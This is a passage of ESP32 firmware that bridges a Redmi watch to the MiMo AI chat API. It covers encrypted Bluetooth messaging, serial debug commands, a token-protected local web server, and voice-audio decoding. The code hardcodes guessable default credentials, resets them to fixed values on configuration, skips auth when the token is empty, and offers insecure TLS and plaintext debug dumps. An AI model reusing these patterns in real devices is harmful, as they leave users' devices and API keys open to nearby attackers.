    if (!authenticated) { Serial.println("WATCH_BRIDGE_AUTH_TIMEOUT"); break; }
    Serial.println("WATCH_BRIDGE_AUTH_OK");

    if (!ensureScratchBuffers()) {
      Serial.println("WATCH_BRIDGE_SCRATCH_UNAVAILABLE");
      break;
    }
    uint8_t* pb = gRawCommandPayloadScratch;
    size_t pbLength = 0;
    uint8_t sequence = 2;
    if (!buildQuickAppListRequest(pb, kSppV2PayloadMax, pbLength) ||
        !sendEncryptedWatchPb(sequence, encKey, pb, pbLength)) {
      Serial.println("WATCH_BRIDGE_APP_LIST_WRITE_FAILED");
      break;
    }
    Serial.println("WATCH_BRIDGE_APP_LIST_REQUEST_SENT");
    const uint32_t listDeadline = millis() + kWatchBridgeResponseTimeoutMs;
    while (millis() < listDeadline && !app.found) {
      if (!readSppV2Frame(frame, listDeadline - millis())) break;
      if (frame.type != 3) continue;
      writeSppV2Frame(1, frame.sequence, nullptr, 0);
      const uint8_t* incoming = nullptr; size_t incomingLength = 0;
      if (decryptWatchPb(frame, decKey, incoming, incomingLength)) parseQuickAppList(incoming, incomingLength, app);
    }
    if (!app.found) { Serial.println("WATCH_BRIDGE_HOSHINO_APP_NOT_FOUND"); break; }
    Serial.printf("WATCH_BRIDGE_HOSHINO_APP_FOUND fingerprint_bytes=%u fingerprint_sha1=%s\n",
                  static_cast<unsigned>(app.fingerprintLength), hexBytes(app.fingerprint, app.fingerprintLength).c_str());

    const bool pong = wakeQuickAppRobust(app, sequence, encKey, decKey, pb, kSppV2PayloadMax, pbLength);
    if (!pong) Serial.println("WATCH_BRIDGE_WAKE_TIMEOUT");
    Serial.println(pong ? "WATCH_BRIDGE_PONG_OK" : "WATCH_BRIDGE_PONG_TIMEOUT");
    if (!pong) {
      if (benchmarkMode == 10) {
        Serial.println("FINAL_ACCEPTANCE_RESULT wake=FAIL preflight=NOT_RUN control=NOT_RUN echo256=NOT_RUN decode256=NOT_RUN durable_ack_retry=NOT_RUN segment256=NOT_RUN push=NOT_RUN FAIL");
      }
      break;
    }
    if (benchmarkMode == 2 || benchmarkMode == 1 || benchmarkMode == 3 || benchmarkMode == 4 || benchmarkMode == 5 || benchmarkMode == 6 || benchmarkMode == 7 || benchmarkMode == 8 || benchmarkMode == 9 || benchmarkMode == 10) {
      // The isolated 256 KiB probe disproved sequence-wrap as the current first
      // failure: it stalls before the guard threshold. Keep normal benchmark
      // modes on the raw transport sequence so a later 255->0 issue, if real,
      // remains observable instead of being hidden by a speculative workaround.
      const bool renewalExperiment = benchmarkMode == 4;
      const bool pacedExperiment = benchmarkMode == 5;
      const bool coalescedTxExperiment = benchmarkMode == 8;  // retained as compatibility alias; coalesced is now production default
      if (renewalExperiment) configureBenchSessionRenewal(secret, encKey, decKey);
      gSppTxCoalesced = true;
      Serial.println("SPP_TX_MODE coalesced=true production_default legacy_segment_bytes=16 disabled=true");
      gBenchInterChunkGapMs = pacedExperiment ? kBenchPacedChunkGapMs : 0;
      if (pacedExperiment) Serial.printf("BENCH_PACING enabled gap_ms=%lu\n", static_cast<unsigned long>(gBenchInterChunkGapMs));
      if (benchmarkMode == 2) runWatchBenchmarkQuick(app, sequence, encKey, decKey);
      else if (benchmarkMode == 3 || benchmarkMode == 4 || benchmarkMode == 5) runWatchBenchmark256K(app, sequence, encKey, decKey);
      else if (benchmarkMode == 6 || benchmarkMode == 8) runWatchStreamProbe(app, sequence, encKey, decKey, "echo");
      else if (benchmarkMode == 7) runWatchStreamProbe(app, sequence, encKey, decKey, "decode");
      else if (benchmarkMode == 9) runWatchBenchmark256KSegment32K(app, sequence, encKey, decKey);
      else if (benchmarkMode == 10) runWatchFinalAcceptance(app, sequence, encKey, decKey);
      else runWatchBenchmark(app, sequence, encKey, decKey);
      gBenchInterChunkGapMs = 0;
      gSppTxCoalesced = true;
      if (renewalExperiment) clearBenchSessionRenewal();
      break;
    }

    const uint32_t inboxNonce = esp_random();
    const int writeLength = snprintf(reinterpret_cast<char*>(pb), kSppV2PayloadMax,
      "{\"v\":2,\"id\":\"esp32_write\",\"timestamp\":%lu,\"type\":\"esp32_bridge_write\",\"payload\":{\"name\":\"smoke_%08lx.json\",\"text\":\"{\\\"source\\\":\\\"esp32\\\",\\\"transport\\\":\\\"spp_v2\\\",\\\"kind\\\":\\\"smoke\\\"}\"}}",
      static_cast<unsigned long>(millis()), static_cast<unsigned long>(inboxNonce));
    if (writeLength <= 0 || static_cast<size_t>(writeLength) >= kSppV2PayloadMax || !buildQuickAppMessage(app, pb, static_cast<size_t>(writeLength), pb, kSppV2PayloadMax, pbLength) || !sendEncryptedWatchPb(sequence, encKey, pb, pbLength)) {
      Serial.println("WATCH_BRIDGE_INBOX_WRITE_FAILED");
      break;
    }
    Serial.println("WATCH_BRIDGE_INBOX_WRITE_SENT");
    bool inboxWriteOk = false, inboxWriteAnswered = false;
    const uint32_t writeDeadline = millis() + kWatchBridgeResponseTimeoutMs;
    while (millis() < writeDeadline) {
      if (!readSppV2Frame(frame, writeDeadline - millis())) break;
      if (frame.type != 3) continue;
      writeSppV2Frame(1, frame.sequence, nullptr, 0);
      const uint8_t* incoming = nullptr; size_t incomingLength = 0, contentLength = 0; const uint8_t* content = nullptr;
      if (decryptWatchPb(frame, decKey, incoming, incomingLength) && parseQuickAppMessage(incoming, incomingLength, content, contentLength)) {
        Serial.printf("WATCH_BRIDGE_RX bytes=%u\n", static_cast<unsigned>(contentLength));
        if (containsAscii(content, contentLength, "\"type\":\"esp32_bridge_ack\"")) {
          inboxWriteAnswered = true;
          if (containsAscii(content, contentLength, "\"ok\":true") || containsAscii(content, contentLength, "\"ok\":1")) {
            inboxWriteOk = true;
          } else if (containsAscii(content, contentLength, "inbox_entry_exists")) {
            Serial.println("WATCH_BRIDGE_INBOX_ACK_EXISTS");
          } else if (containsAscii(content, contentLength, "inbox_mkdir_failed")) {
            Serial.println("WATCH_BRIDGE_INBOX_ACK_MKDIR_FAILED");
          } else if (containsAscii(content, contentLength, "inbox_write_failed")) {
            Serial.println("WATCH_BRIDGE_INBOX_ACK_WRITE_FAILED");
          } else {
            Serial.println("WATCH_BRIDGE_INBOX_ACK_REJECTED");
          }
          break;
        }
      }
    }
    Serial.println(inboxWriteOk ? "WATCH_BRIDGE_INBOX_WRITE_OK" : (inboxWriteAnswered ? "WATCH_BRIDGE_INBOX_WRITE_REJECTED" : "WATCH_BRIDGE_INBOX_WRITE_TIMEOUT"));
  } while (false);

  watchBt.disconnect(); watchBt.end();
  mbedtls_platform_zeroize(secret, sizeof(secret)); mbedtls_platform_zeroize(phoneNonce, sizeof(phoneNonce)); mbedtls_platform_zeroize(step3, sizeof(step3));
  mbedtls_platform_zeroize(encKey, sizeof(encKey)); mbedtls_platform_zeroize(decKey, sizeof(decKey)); mbedtls_platform_zeroize(app.fingerprint, sizeof(app.fingerprint));
  secretText = "";
}

// ESP32 独立 DNS 自测（不经过手表 ch7 / custom netif / NAPT 路径）。
// 直接走 WiFi STA -> 网关 -> DNS 服务器，用于验证 WiFi/ARP/网关/外网/DNS 本身。
static void espDnsSelfTestCb(const char* name, const ip_addr_t* ipaddr, void* arg) {
  (void)arg;
  if (ipaddr != nullptr) {
    char ipbuf[48]{};
    if (IP_IS_V4(ipaddr)) {
      const ip4_addr_t* a = ip_2_ip4(ipaddr);
      snprintf(ipbuf, sizeof(ipbuf), "%d.%d.%d.%d", ip4_addr1(a), ip4_addr2(a), ip4_addr3(a), ip4_addr4(a));
    } else {
      snprintf(ipbuf, sizeof(ipbuf), "<ipv6>");
    }
    Serial.printf("ESP_DNS_SELFTEST_RX name=%s ip=%s\n", name ? name : "?", ipbuf);
  } else {
    Serial.printf("ESP_DNS_SELFTEST_FAIL name=%s reason=resolve_timeout\n", name ? name : "?");
  }
}

void handleWatchProbeSerial() {
  static String command;
  while (Serial.available()) {
    char c = static_cast<char>(Serial.read());
    if (c == '\r') continue;
    if (c != '\n') {
      // WATCH_CONFIG with ssid + wifi_pass + watch_mac + watch_auth +
      // auto_connect is ~137 chars; keep a generous 256-byte buffer.
      if (command.length() < 256) command += c;
      continue;
    }
    command.trim();
    if (command.startsWith("WATCH_PROBE ")) probeWatchClassic(command.substring(12));
    else if (command == "WATCH_SDP_CLEAR") {
      clearWatchSdpCache("serial_clear");
      Serial.println("WATCH_SDP_CACHE_CLEARED");
    }
    else if (command.startsWith("WATCH_SDP ")) probeWatchSdp(command.substring(10));
    else if (command.startsWith("WATCH_SPP ")) connectWatchSpp(command.substring(10));
    else if (command.startsWith("WATCH_SPP_CHANNEL ")) {
      const String args = command.substring(18); const int separator = args.indexOf(' ');
      if (separator > 0) connectWatchSppChannel(args.substring(0, separator), args.substring(separator + 1).toInt());
      else Serial.println("WATCH_SPP_CHANNEL_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_VERSION ")) probeWatchSppVersion(command.substring(14));
    else if (command.startsWith("WATCH_SESSION ")) probeWatchSppSession(command.substring(14));
    else if (command == "WATCH_RAW_TRACE_ON") {
      gWatchRawTraceEnabled = true;
      Serial.println("WATCH_RAW_TRACE_ON private_local_only=true");
    }
    else if (command == "WATCH_RAW_TRACE_OFF") {
      gWatchRawTraceEnabled = false;
      Serial.println("WATCH_RAW_TRACE_OFF");
    }
    else if (command == "WATCH_SETUP") {
      // 串口命令触发配网：写标志 + 重启，重启后进入 AP 配网模式。
      Serial.println("SETUP_MODE_REASON serial_command (save flag + reboot)");
      prefs.putBool("force_setup", true);
      delay(300);
      ESP.restart();
    }
    else if (command == "WATCH_DECRYPT_ROUND3") {
      dumpRound3BootstrapPlaintext();
    }
    else if (command == "ESP_DNS_SELFTEST") {
      // 独立 DNS 自测：ESP32 直接经 WiFi STA 解析 example.com，
      // 完全绕开手表 ch7 / custom netif / NAPT 路径。
      Serial.println("ESP_DNS_SELFTEST_TX name=example.com");
      ip_addr_t resolved;
      const err_t err = dns_gethostbyname("example.com", &resolved, espDnsSelfTestCb, nullptr);
      if (err == ERR_OK) {
        char ipbuf[48]{};
        if (IP_IS_V4(&resolved)) {
          const ip4_addr_t* a = ip_2_ip4(&resolved);
          snprintf(ipbuf, sizeof(ipbuf), "%d.%d.%d.%d", ip4_addr1(a), ip4_addr2(a), ip4_addr3(a), ip4_addr4(a));
        }
        Serial.printf("ESP_DNS_SELFTEST_RX_CACHED name=example.com ip=%s\n", ipbuf);
      } else if (err == ERR_INPROGRESS) {
        Serial.println("ESP_DNS_SELFTEST_PENDING async=true wait=callback");
      } else {
        Serial.printf("ESP_DNS_SELFTEST_ERR err=%d\n", static_cast<int>(err));
      }
    }
    else if (command.startsWith("WATCH_CONFIG ")) {
      // Syntax: WATCH_CONFIG ssid=xxx wifi_pass=yyy watch_mac=AA:BB:CC:DD:EE:FF watch_auth=32hex
      String args = command.substring(13);
      int sep, end;
      // First argument has no leading space
      if (args.startsWith("ssid=")) {
        end = args.indexOf(' '); if (end < 0) end = args.length();
        ssid = args.substring(5, end); prefs.putString("ssid", ssid);
      }
      if ((sep = args.indexOf(" wifi_pass=")) >= 0) {
        end = args.indexOf(' ', sep + 11); if (end < 0) end = args.length();
        wifiPass = args.substring(sep + 11, end); prefs.putString("wifi_pass", wifiPass);
      }
      if ((sep = args.indexOf(" watch_mac=")) >= 0) {
        end = args.indexOf(' ', sep + 11); if (end < 0) end = args.length();
        watchMac = args.substring(sep + 11, end); prefs.putString("watch_mac", watchMac);
      }
      if ((sep = args.indexOf(" watch_auth=")) >= 0) {
        end = args.indexOf(' ', sep + 12); if (end < 0) end = args.length();
        watchAuthKey = args.substring(sep + 12, end); prefs.putString("watch_auth", watchAuthKey);
      }
      if ((sep = args.indexOf(" auto_connect=")) >= 0) {
        autoConnectWatch = args.substring(sep + 14) == "1";
        prefs.putBool("watch_auto", autoConnectWatch);
      }
      prefs.putString("local_token", "hoshino-local");
      prefs.putString("ap_pass", "hoshino-setup");
      Serial.printf("WATCH_CONFIG_SAVED ssid=%s mac=%s auth=%s\n",
                    ssid.c_str(), watchMac.c_str(), watchAuthKey.length() == 32 ? "ok" : "missing");
      if (!ssid.isEmpty()) { WiFi.mode(WIFI_STA); WiFi.begin(ssid.c_str(), wifiPass.c_str()); Serial.println("WIFI_CONNECTING_STA_ONLY"); uint32_t wstart=millis(); while(WiFi.status()!=WL_CONNECTED && millis()-wstart<15000){delay(250);} Serial.printf("WIFI_CONFIG_RESULT connected=%s ip=%s\n", WiFi.status()==WL_CONNECTED?"true":"false", WiFi.localIP().toString().c_str()); }
    }
    else if (command.startsWith("WATCH_AUTH ")) {
      const String args = command.substring(11); const int separator = args.indexOf(' ');
      if (separator > 0) authenticateWatchSpp(args.substring(0, separator), args.substring(separator + 1));
      else Serial.println("WATCH_AUTH_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_BRIDGE ")) {
      const String args = command.substring(13); const int separator = args.indexOf(' ');
      if (separator > 0) bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1));
      else Serial.println("WATCH_BRIDGE_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_BENCH_QUICK ")) {
      const String args = command.substring(18); const int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_BENCH_QUICK_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 2); }
      else Serial.println("WATCH_BENCH_QUICK_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_STREAM_256K_ECHO ")) {
      String args = command.substring(23); int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_STREAM_256K_ECHO_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 6); }
      else Serial.println("WATCH_STREAM_256K_ECHO_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_STREAM_256K_ECHO_COALESCED ")) {
      String args = command.substring(33); int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_STREAM_256K_ECHO_COALESCED_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 8); }
      else Serial.println("WATCH_STREAM_256K_ECHO_COALESCED_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_STREAM_256K_DECODE ")) {
      String args = command.substring(25); int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_STREAM_256K_DECODE_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 7); }
      else Serial.println("WATCH_STREAM_256K_DECODE_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_BENCH_256K_SEG32K ")) {
      const String args = command.substring(24); const int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_BENCH_256K_SEG32K_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 9); }
      else Serial.println("WATCH_BENCH_256K_SEG32K_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_BENCH_256K_RENEW ")) {
      const String args = command.substring(23); const int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_BENCH_256K_RENEW_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 4); }
      else Serial.println("WATCH_BENCH_256K_RENEW_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_BENCH_256K_PACED ")) {
      const String args = command.substring(23); const int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_BENCH_256K_PACED_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 5); }
      else Serial.println("WATCH_BENCH_256K_PACED_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_BENCH_256K ")) {
      const String args = command.substring(17); const int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_BENCH_256K_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 3); }
      else Serial.println("WATCH_BENCH_256K_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_FINAL_ACCEPTANCE ")) {
      String args = command.substring(23); const int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_FINAL_ACCEPTANCE_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 10); }
      else Serial.println("WATCH_FINAL_ACCEPTANCE_INVALID_INPUT");
    }
    else if (command.startsWith("WATCH_BENCH ")) {
      const String args = command.substring(12); const int separator = args.indexOf(' ');
      if (separator > 0) { Serial.println("WATCH_BENCH_COMMAND_RECEIVED"); bridgeWatchQuickApp(args.substring(0, separator), args.substring(separator + 1), 1); }
      else Serial.println("WATCH_BENCH_INVALID_INPUT");
    }
    command = "";
  }
}

void loadConfig() {
  prefs.begin("hoshino", false);
  ssid = readConfigString("ssid", "");
  wifiPass = readConfigString("wifi_pass", "");
  baseUrl = cleanBase(readConfigString("base_url", "https://api.xiaomimimo.com/v1"));
  apiKey = readConfigString("api_key", "");
  model = readConfigString("model", "mimo-v2.5-pro");
  watchMac = readConfigString("watch_mac", "");
  watchAuthKey = readConfigString("watch_auth", "");
  localToken = readConfigString("local_token", "hoshino-local");
  caPem = readConfigString("ca_pem", "");
  apPassword = readConfigString("ap_pass", "12345678");
  if (apPassword.length() < 8) apPassword = "12345678";
  maxTokens = prefs.getInt("max_tokens", 512);
  allowInsecureTls = prefs.getBool("insecure_tls", false);
  autoConnectWatch = prefs.getBool("watch_auto", false);
  autoFactoryResetEnabled = prefs.getBool("auto_reset", false);
  captureChannel8 = prefs.getBool("capture_ch8", false);
}

bool authorized() {
  if (localToken.isEmpty()) return true;
  String h = server.header("Authorization");
  if (h == "Bearer " + localToken) return true;
  return server.header("X-Hoshino-Token") == localToken;
}

void jsonError(int code, const char* err, const String& message) {
  JsonDocument d;
  d["ok"] = false; d["error"] = err; d["message"] = message;
  String out; serializeJson(d, out);
  server.send(code, "application/json; charset=utf-8", out);
}

void sendJson(int code, JsonDocument& d) {
  String out; serializeJson(d, out);
  server.send(code, "application/json; charset=utf-8", out);
}

bool requireAuth() {
  if (authorized()) return true;
  jsonError(401, "unauthorized", "invalid local token");
  return false;
}

bool isSetupApClient() {
  return server.client().localIP() == WiFi.softAPIP();
}

bool requireSetupAp() {
  if (isSetupApClient()) return true;
  jsonError(403, "setup_ap_required", "Sensitive setup is only available through the Hoshino-Bridge SoftAP");
  return false;
}

void recordWatchFetchProbe() {
  String entry = "WATCH_FETCH_PROBE peer=" + server.client().remoteIP().toString() + " path=" + server.uri();
  fetchTrace[fetchTraceNext] = entry;
  fetchTraceNext = (fetchTraceNext + 1) % kFetchTraceEntries;
  if (fetchTraceCount < kFetchTraceEntries) ++fetchTraceCount;
  Serial.println(entry);
}

void handleFetchTrace() {
  if (!requireSetupAp()) return;
  JsonDocument d;
  d["ok"] = true;
  JsonArray entries = d["entries"].to<JsonArray>();
  for (size_t offset = 0; offset < fetchTraceCount; ++offset) {
    const size_t index = (fetchTraceNext + kFetchTraceEntries - fetchTraceCount + offset) % kFetchTraceEntries;
    entries.add(fetchTrace[index]);
  }
  sendJson(200, d);
}

String body() {
  String b = server.arg("plain");
  if (b.length() > kMaxBody) return "";
  return b;
}

bool beginHttp(const String& url, HTTPClient& http, WiFiClient& plain, WiFiClientSecure& secure, String& error) {
  http.setTimeout(kHttpTimeoutMs);
  if (url.startsWith("https://")) {
    if (!caPem.isEmpty()) secure.setCACert(caPem.c_str());
    else if (allowInsecureTls) secure.setInsecure();
    else {
      error = "https_ca_missing: paste the issuing root CA in WebUI or explicitly enable insecure TLS for development";
      return false;
    }
    return http.begin(secure, url);
  }
  return http.begin(plain, url);
}

bool mimoRequest(const String& userText, String& answer, String& error) {
  if (WiFi.status() != WL_CONNECTED) { error = "wifi_not_connected"; return false; }
  if (apiKey.isEmpty()) { error = "mimo_api_key_missing"; return false; }
  if (baseUrl.isEmpty()) { error = "mimo_base_url_missing"; return false; }
  if (userText.isEmpty() || userText.length() > 8000) { error = "invalid_input"; return false; }

  String url = cleanBase(baseUrl) + "/chat/completions";
  WiFiClient plain;
  WiFiClientSecure secure;
  HTTPClient http;
  if (!beginHttp(url, http, plain, secure, error)) return false;
  http.addHeader("Content-Type", "application/json");
  http.addHeader("Authorization", "Bearer " + apiKey);

  JsonDocument req;
  req["model"] = model;
  req["stream"] = false;
  req["max_completion_tokens"] = constrain(maxTokens, 1, 4096);
  JsonObject thinking = req["thinking"].to<JsonObject>();
  thinking["type"] = "disabled";
  JsonArray messages = req["messages"].to<JsonArray>();
  JsonObject system = messages.add<JsonObject>();
  system["role"] = "system";
  system["content"] = "You are MiMo, an AI assistant used through a small watch bridge. Reply concisely.";
  JsonObject user = messages.add<JsonObject>();
  user["role"] = "user";
  user["content"] = userText;
  String payload; serializeJson(req, payload);

  int code = http.POST(payload);
  String response = http.getString();
  http.end();
  if (code < 200 || code >= 300) {
    error = "upstream_http_" + String(code) + ":" + response.substring(0, 512);
    return false;
  }
  JsonDocument res;
  DeserializationError de = deserializeJson(res, response);
  if (de) { error = "upstream_json_invalid"; return false; }
  const char* text = res["choices"][0]["message"]["content"] | nullptr;
  if (!text) { error = "upstream_content_missing"; return false; }
  answer = String(text);
  if (answer.length() > 12000) answer = answer.substring(0, 12000);
  return true;
}

void resetWatchConversationContext(const char* reason) {
  const bool locked = gBridgeStateMutex && xSemaphoreTake(gBridgeStateMutex, pdMS_TO_TICKS(250)) == pdTRUE;
  memset(gWatchContext, 0, sizeof(gWatchContext));
  gWatchContextCount = 0;
  gWatchContextNext = 0;
  gWatchContextLastMs = millis();
  if (locked) xSemaphoreGive(gBridgeStateMutex);
  Serial.printf("WATCH_AI_CONTEXT_RESET reason=%s\n", reason ? reason : "unknown");
}

void maybeExpireWatchConversationContext() {
  if (gWatchContextCount == 0 || gWatchContextLastMs == 0) return;
  if (millis() - gWatchContextLastMs >= kXiaoAiContextIdleResetMs) resetWatchConversationContext("idle_timeout");
}

void appendWatchConversationTurn(const String& userText, const String& assistantText) {
  const bool locked = gBridgeStateMutex && xSemaphoreTake(gBridgeStateMutex, pdMS_TO_TICKS(250)) == pdTRUE;
  WatchConversationTurn& turn = gWatchContext[gWatchContextNext];
  snprintf(turn.user, sizeof(turn.user), "%s", userText.c_str());
  snprintf(turn.assistant, sizeof(turn.assistant), "%s", assistantText.c_str());
  gWatchContextNext = (gWatchContextNext + 1) % kWatchContextTurns;
  if (gWatchContextCount < kWatchContextTurns) ++gWatchContextCount;
  gWatchContextLastMs = millis();
  if (locked) xSemaphoreGive(gBridgeStateMutex);
}

bool mimoWatchRequest(const String& userText, String& answer, String& error) {
  if (WiFi.status() != WL_CONNECTED) { error = "wifi_not_connected"; return false; }
  if (apiKey.isEmpty()) { error = "mimo_api_key_missing"; return false; }
  if (baseUrl.isEmpty()) { error = "mimo_base_url_missing"; return false; }
  if (userText.isEmpty() || userText.length() > 8000) { error = "invalid_input"; return false; }
  maybeExpireWatchConversationContext();

  String url = cleanBase(baseUrl) + "/chat/completions";
  WiFiClient plain;
  WiFiClientSecure secure;
  HTTPClient http;
  if (!beginHttp(url, http, plain, secure, error)) return false;
  http.addHeader("Content-Type", "application/json");
  http.addHeader("Authorization", "Bearer " + apiKey);

  JsonDocument req;
  req["model"] = model;
  req["stream"] = false;
  req["max_completion_tokens"] = constrain(maxTokens, 1, 4096);
  JsonObject thinking = req["thinking"].to<JsonObject>();
  thinking["type"] = "disabled";
  JsonArray messages = req["messages"].to<JsonArray>();
  JsonObject system = messages.add<JsonObject>();
  system["role"] = "system";
  system["content"] = "You are MiMo behind a Redmi Watch assistant bridge. Keep answers concise and preserve conversational context. If a request needs a live tool or watch presentation that the bridge has not implemented yet, answer with the useful text result only; do not invent device-side tool events.";

  WatchConversationTurn contextSnapshot[kWatchContextTurns]{};
  size_t contextCount = 0;
  {
    const bool locked = gBridgeStateMutex && xSemaphoreTake(gBridgeStateMutex, pdMS_TO_TICKS(250)) == pdTRUE;
    contextCount = gWatchContextCount;
    const size_t first = (gWatchContextNext + kWatchContextTurns - contextCount) % kWatchContextTurns;
    for (size_t i = 0; i < contextCount; ++i) contextSnapshot[i] = gWatchContext[(first + i) % kWatchContextTurns];
    if (locked) xSemaphoreGive(gBridgeStateMutex);
  }
  for (size_t i = 0; i < contextCount; ++i) {
    const WatchConversationTurn& turn = contextSnapshot[i];
    if (turn.user[0]) {
      JsonObject priorUser = messages.add<JsonObject>();
      priorUser["role"] = "user";
      priorUser["content"] = turn.user;
    }
    if (turn.assistant[0]) {
      JsonObject priorAssistant = messages.add<JsonObject>();
      priorAssistant["role"] = "assistant";
      priorAssistant["content"] = turn.assistant;
    }
  }
  JsonObject user = messages.add<JsonObject>();
  user["role"] = "user";
  user["content"] = userText;
  String payload; serializeJson(req, payload);

  int code = http.POST(payload);
  String response = http.getString();
  http.end();
  if (code < 200 || code >= 300) {
    error = "upstream_http_" + String(code) + ":" + response.substring(0, 512);
    return false;
  }
  JsonDocument res;
  if (deserializeJson(res, response)) { error = "upstream_json_invalid"; return false; }
  const char* text = res["choices"][0]["message"]["content"] | nullptr;
  if (!text) { error = "upstream_content_missing"; return false; }
  answer = String(text);
  if (answer.length() > 12000) answer = answer.substring(0, 12000);
  appendWatchConversationTurn(userText, answer);
  return true;
}



// ---- MiMo ASR pipeline: watch Opus aggregate -> PCM16 WAV -> streamed Base64 -> MiMo ----
void writeLe16(File& f, uint16_t value) {
  const uint8_t b[] = {static_cast<uint8_t>(value & 0xff), static_cast<uint8_t>((value >> 8) & 0xff)};
  f.write(b, sizeof(b));
}

void writeLe32(File& f, uint32_t value) {
  const uint8_t b[] = {
      static_cast<uint8_t>(value & 0xff), static_cast<uint8_t>((value >> 8) & 0xff),
      static_cast<uint8_t>((value >> 16) & 0xff), static_cast<uint8_t>((value >> 24) & 0xff)};
  f.write(b, sizeof(b));
}

bool writePcmWavHeader(File& wav, uint32_t pcmBytes) {
  if (!wav || !wav.seek(0, SeekSet)) return false;
  wav.write(reinterpret_cast<const uint8_t*>("RIFF"), 4);
  writeLe32(wav, 36u + pcmBytes);
  wav.write(reinterpret_cast<const uint8_t*>("WAVEfmt "), 8);
  writeLe32(wav, 16);
  writeLe16(wav, 1); // PCM
  writeLe16(wav, kWatchAsrChannels);
  writeLe32(wav, kWatchAsrSampleRate);
  writeLe32(wav, kWatchAsrSampleRate * kWatchAsrChannels * 2u);
  writeLe16(wav, kWatchAsrChannels * 2u);
  writeLe16(wav, 16);
  wav.write(reinterpret_cast<const uint8_t*>("data"), 4);
  writeLe32(wav, pcmBytes);
  return wav.position() == 44;
}

bool decodeOneWatchOpusFrame(OpusDecoder* decoder, const uint8_t* frame, size_t frameLength,
                             File& wav, uint32_t& pcmBytes, uint32_t& decodedFrames, String& error) {
  if (!decoder || !frame || !frameLength) { error = "opus_invalid_frame"; return false; }
  int16_t pcm[1920]{}; // enough for 120 ms at 16 kHz; observed frames are 20 ms.
  const int samples = opus_decode(decoder, frame, static_cast<opus_int32>(frameLength), pcm,
                                  sizeof(pcm) / sizeof(pcm[0]), 0);
  if (samples < 0) {
    error = "opus_decode_" + String(samples);
    return false;
  }
  const size_t bytes = static_cast<size_t>(samples) * sizeof(int16_t);
  if (pcmBytes + bytes > kWatchAsrPcmMaxBytes) {
    error = "audio_too_long_max_15s";
    return false;
  }
  if (wav.write(reinterpret_cast<const uint8_t*>(pcm), bytes) != bytes) {
    error = "wav_write_failed";
    return false;
  }
  pcmBytes += bytes;
  ++decodedFrames;
  return true;
}

bool decodeWatchOpusPacketsToWav(const char* packetPath, const char* wavPath, String& error) {
  if (!gWatchStreamCaptureFsReady) { error = "spiffs_unavailable"; return false; }
  File packets = SPIFFS.open(packetPath, FILE_READ);
  if (!packets) { error = "packet_file_missing"; return false; }
  SPIFFS.remove(wavPath);
  File wav = SPIFFS.open(wavPath, FILE_WRITE);
  if (!wav) { packets.close(); error = "wav_open_failed"; return false; }
  uint8_t blank[44]{};
  if (wav.write(blank, sizeof(blank)) != sizeof(blank)) {
    packets.close(); wav.close(); SPIFFS.remove(wavPath); error = "wav_header_reserve_failed"; return false;
  }

  int opusError = OPUS_OK;
  OpusDecoder* decoder = opus_decoder_create(kWatchAsrSampleRate, kWatchAsrChannels, &opusError);
  if (!decoder || opusError != OPUS_OK) {
    packets.close(); wav.close(); SPIFFS.remove(wavPath);
    error = "opus_decoder_create_" + String(opusError);
    if (decoder) opus_decoder_destroy(decoder);
    return false;
  }

  uint8_t aggregate[kWatchStreamPacketMax]{};
  uint32_t pcmBytes = 0, decodedFrames = 0, aggregates = 0;
  bool ok = true;
  while (packets.available() && ok) {
    uint8_t lenBytes[2]{};
    if (packets.read(lenBytes, 2) != 2) { error = "packet_length_truncated"; ok = false; break; }
    const size_t length = (static_cast<size_t>(lenBytes[0]) << 8) | lenBytes[1];
    if (!length || length > sizeof(aggregate) || packets.read(aggregate, length) != static_cast<int>(length)) {
      error = "packet_payload_truncated"; ok = false; break;
    }
    ++aggregates;

    bool fixed80 = length >= kWatchOpusSubframeBytes && (length % kWatchOpusSubframeBytes) == 0;
    if (fixed80) {
      for (size_t offset = 0; offset < length; offset += kWatchOpusSubframeBytes) {
        if (aggregate[offset] != 0xB8) { fixed80 = false; break; }
      }
    }
    if (fixed80) {
      for (size_t offset = 0; offset < length; offset += kWatchOpusSubframeBytes) {
        if (!decodeOneWatchOpusFrame(decoder, aggregate + offset, kWatchOpusSubframeBytes,
                                     wav, pcmBytes, decodedFrames, error)) { ok = false; break; }
      }
    } else {
      // Fallback for a future firmware that stops aggregating fixed 80-byte CBR frames.
      if (!decodeOneWatchOpusFrame(decoder, aggregate, length, wav, pcmBytes, decodedFrames, error)) ok = false;
    }
  }
  opus_decoder_destroy(decoder);
  packets.close();

